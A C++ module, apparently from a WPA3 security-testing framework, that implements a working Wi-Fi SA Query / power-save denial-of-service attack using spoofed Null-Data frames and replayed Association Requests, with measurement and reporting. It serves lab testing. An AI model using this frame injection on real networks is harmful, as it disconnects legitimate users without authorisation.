#include "attacks/DoS_soft/sa_query_dos/sa_query_dos.h"
#include <chrono>
#include <filesystem>
#include <tins/tins.h>
#include "../../../../include/net_parser/dot11/dot11_defs.h"
#include "attacks/components/setup_connections.h"
#include "attacks/mc_mitm/MonitorSocket.h"
#include "attacks/mc_mitm/wifi_util.h"
#include "interrupt.h"
#include "logger/error_log.h"
#include "logger/log.h"
#include "logger/report.h"
#include "observer/iperf_wrapper.h"
#include "observer/tshark_wrapper.h"
#include "system/hw_capabilities.h"
namespace wpa3_tester::sa_query_dos {
using namespace std;
using namespace chrono;
using namespace Tins;
using namespace filesystem;
frame_raw_t capture_assoc_frame(RunStatus &rs, const seconds timeout) {
	const auto attacker = rs.get_actor("attacker");
	const MacAddr ap_mac = rs.get_actor("ap").get(SK::permanent_mac);
	MonitorSocket sock(attacker->get(SK::iface), attacker[SK::netns]);
	sock.set_filter("wlan type mgt subtype assoc-req or wlan type mgt subtype reassoc-req");
	frame_raw_t result;
	sock.recv_loop(steady_clock::now() + timeout, [&](MonitorSocket::RecvResult r) -> bool {
		const uint16_t rt_len = radiotap::get_rt_len(r.raw);
		if(!rt_len || r.raw.size() < rt_len + sizeof(dot11::MgmtHdr)) return false;
		const auto *addr1 = r.raw.data() + rt_len + offsetof(dot11::MgmtHdr, addr1);
		if(!equal(ap_mac.bytes.begin(), ap_mac.bytes.end(), addr1)) return false;
		result = std::move(r.raw);
		return true;
	});
	if(result.empty()) log(LogLevel::WARNING, "SA Query DoS: AssocReq not captured within {} s", timeout.count());
	else log(LogLevel::INFO, "SA Query DoS: captured AssocReq on {}", attacker->get(SK::iface));
	return result;
}
bool client_is_connected(RunStatus &rs) {
	const auto client = rs.get_actor("client");
	const auto out =
		hw_capabilities::run_cmd_output({ "wpa_cli", "-i", client.get(SK::iface), "status" }, client[SK::netns]);
	return out.find("wpa_state=COMPLETED") != string::npos;
}
bool wait_client_state(RunStatus &rs, const bool connected, const seconds timeout) {
	const auto deadline = steady_clock::now() + timeout;
	while(steady_clock::now() < deadline) {
		if(client_is_connected(rs) == connected) return true;
		interruptible_sleep(seconds(1));
	}
	return client_is_connected(rs) == connected;
}
void setup_attack(RunStatus &rs) {
	rs.start_observers(ObserverRunPolicy::SKIP);
	components::client_ap_setup(rs, false);
}
// Spoof an unprotected Null-Data frame from the client to flip the AP's
// power-save state for that station. The PM bit is not authenticated.
void send_null_ps(RunStatus &rs, const bool power_save) {
	const auto attacker = rs.get_actor("attacker");
	const MacAddr ap_mac = rs.get_actor("ap").get(SK::permanent_mac);
	const MacAddr client_mac = rs.get_actor("client").get(SK::mac);
	const MonitorSocket sock(attacker->get(SK::iface), attacker[SK::netns]);
	Dot11Data frame(tins_mac(ap_mac), tins_mac(client_mac));
	frame.addr3(tins_mac(ap_mac));
	frame.to_ds(1);
	frame.from_ds(0);
	frame.subtype(dot11::DATA_NULL);
	frame.power_mgmt(power_save ? 1 : 0);
	log(LogLevel::INFO, "SA Query DoS: spoofed Null-Data PM={}", power_save ? 1 : 0);
	sock.send(frame, attacker->get_channel());
}
void send_assoc(RunStatus &rs, const frame_raw_t &tmpl, const bool power_save) {
	const auto attacker = rs.get_actor("attacker");
	const MonitorSocket sock(attacker->get(SK::iface), attacker[SK::netns]);
	auto frame = tmpl;
	const uint16_t rt_len = radiotap::get_rt_len(frame);
	if(!rt_len || frame.size() < rt_len + sizeof(dot11::MgmtHdr))
		throw run_err("SA Query DoS: captured frame has no valid radiotap/802.11 header");
	// power management flag
	const size_t fc1 = rt_len + offsetof(dot11::MgmtHdr, fc) + 1;
	if(power_save) frame[fc1] |= dot11::FC1_PWR_MGMT;
	else frame[fc1] &= static_cast<uint8_t>(~dot11::FC1_PWR_MGMT);
	// fresh sequence number to prevent AP duplicate detection
	static uint16_t seq_bump = 0;
	const size_t seq_off = rt_len + offsetof(dot11::MgmtHdr, seq_ctl);
	const auto sc = static_cast<uint16_t>(frame[seq_off] | (frame[seq_off + 1] << 8));
	const uint16_t frag = sc & dot11::SEQCTL_FRAG_MASK;
	const auto seq =
		static_cast<uint16_t>(((sc >> dot11::SEQCTL_SEQ_SHIFT) + seq_bump++) % dot11::SEQ_NUM_MOD);
	frame[seq_off] = static_cast<uint8_t>((seq << dot11::SEQCTL_SEQ_SHIFT) | frag);
	frame[seq_off + 1] = static_cast<uint8_t>(seq >> dot11::SEQCTL_SEQ_SHIFT);
	log(LogLevel::INFO, "SA Query DoS: injecting AssocReq PM={} (seq={})", power_save ? 1 : 0, seq);
	sock.send(frame, attacker->get_channel());
}
// start iperf only after the SA Query phase
// running it earlier keeps the client awake and prevents the AP from buffering the SA Query
void start_iperf_measure(RunStatus &rs, const int iperf_time_sec) {
	if(!rs.config().at("attack_config").value("iperf", false)) return;
	const auto client = rs.get_actor("client");
	const auto ap = rs.get_actor("ap");
	if(!client.is(SK::source, "internal")) {
		log(LogLevel::INFO, "SA Query DoS: iperf skipped (client is not internal)");
		return;
	}
	const string client_ip = client[SK::ip_addr].value_or("");
	const string ap_ip = ap[SK::ip_addr].value_or("");
	if(client_ip.empty() || ap_ip.empty()) {
		log(LogLevel::INFO, "SA Query DoS: iperf skipped (missing client/AP ip_addr)");
		return;
	}
	try {
		observer::start_iperf3_server(rs, "ap_iperf3_server", "ap");
		interruptible_sleep(seconds(1));
		observer::start_iperf3(rs, "client_iperf3_gen", "client", "ap");
		interruptible_sleep(seconds(iperf_time_sec));
	} catch(const exception &e) {
		log(LogLevel::WARNING, "SA Query DoS: iperf measurement failed: {}", e.what());
	}
	rs.process_manager.stop("client_iperf3_gen");
	rs.process_manager.stop("ap_iperf3_server");
}
void run_attack(RunStatus &rs) {
	const auto &cfg = rs.config().at("attack_config");
	const int sleep_before = cfg.value("sleep_before_sec", 5);
	const int sleep_after = cfg.value("sleep_after_sec", 5);
	const int sa_timeout = cfg.value("sa_query_timeout_ms", 1500);
	const int disconnect_wait = cfg.value("disconnect_wait_sec", 15);
	interruptible_sleep(seconds(sleep_before));
	// reconnect for a fresh STA entry and to capture the AssocReq template
	const auto client = rs.get_actor("client");
	log(LogLevel::INFO, "SA Query DoS: forcing client reconnect for a fresh STA entry");
	hw_capabilities::run_cmd({ "wpa_cli", "-i", client.get(SK::iface), "disconnect" }, client[SK::netns], RunPrint::NO_PRINT);
	wait_client_state(rs, false, seconds(8));
	hw_capabilities::run_cmd({ "wpa_cli", "-i", client.get(SK::iface), "reconnect" }, client[SK::netns], RunPrint::NO_PRINT);
	const auto assoc_tmpl = capture_assoc_frame(rs, seconds(30));
	if(assoc_tmpl.empty())
		throw run_err("SA Query DoS: failed to capture the client's Association Request");
	rs.process_manager.write_log_all(ATTACK_START_tag);
	// mark the client asleep before hostapd starts the SA Query,
	// so the query is buffered and the real client never answers it
	log(LogLevel::INFO, "SA Query DoS: pre-mark client asleep");
	send_null_ps(rs, true);
	interruptible_sleep(milliseconds(100));
	log(LogLevel::INFO, "SA Query DoS: stage 1 (PM=1, trigger SA Query)");
	send_assoc(rs, assoc_tmpl, true);
	interruptible_sleep(milliseconds(sa_timeout));
	log(LogLevel::INFO, "SA Query DoS: stage 2 (PM=0, re-associate after SA Query timeout)");
	send_assoc(rs, assoc_tmpl, false);
	interruptible_sleep(milliseconds(500));
	const int iperf_time = cfg.value("iperf_time_sec", 10);
	if(cfg.value("iperf", false)) {
		start_iperf_measure(rs, iperf_time);
		interruptible_sleep(seconds(max(0, disconnect_wait - iperf_time)));
	} else {
		interruptible_sleep(seconds(disconnect_wait));
	}
	rs.process_manager.write_log_all(ATTACK_STOP_tag);
	interruptible_sleep(seconds(sleep_after));
	const auto ap = rs.get_actor("ap");
	if(ap->is_WB()) ap->disconnect();
	rs.process_manager.stop_all();
}
void generate_report(const RunStatus &rs, const vector<unique_ptr<GraphElements>> &elements) {
	report::ReportGuard report(rs.run_folder());
	if(!report) return;
	report << "# SA Query / power-save DoS\n\n";
	report::attack_config_table(report, rs);
	report::attack_mapping_table(report, rs);
	const path graph = observer::tshark::tshark_graph(rs, "attacker", elements);
	if(!graph.empty()) {
		report << "### Attacker capture\n";
		report << "![Attacker SA Query / Deauth graph](" << graph << ")\n\n";
	}
	report << "---\n";
}
void stats_attack(const RunStatus &rs) {
	vector<unique_ptr<GraphElements>> elements;
	rs.log_events(elements, { DISCONNECT, CONNECT, TESTER_TAGS });
	observer::tshark::pcap_events(rs,
		elements,
		{
			// SA Query is a protected action frame - category_code is encrypted, never matches
			{ "attacker",
				"wlan.fc.type == 0 && wlan.fc.subtype == 13 && wlan.fc.protected == 1",
				"SA Query? (protected action)",
				"blue" },
			{ "attacker",
				"wlan.fc.type == 0 && (wlan.fc.subtype == 12 || wlan.fc.subtype == 10)",
				"Deauth/Disassoc",
				"red" },
			{ "attacker", "wlan.fc.type == 0 && wlan.fc.subtype == 0", "AssocReq", "green" },
		});
	generate_report(rs, elements);
	rs.save_result({});
}
}
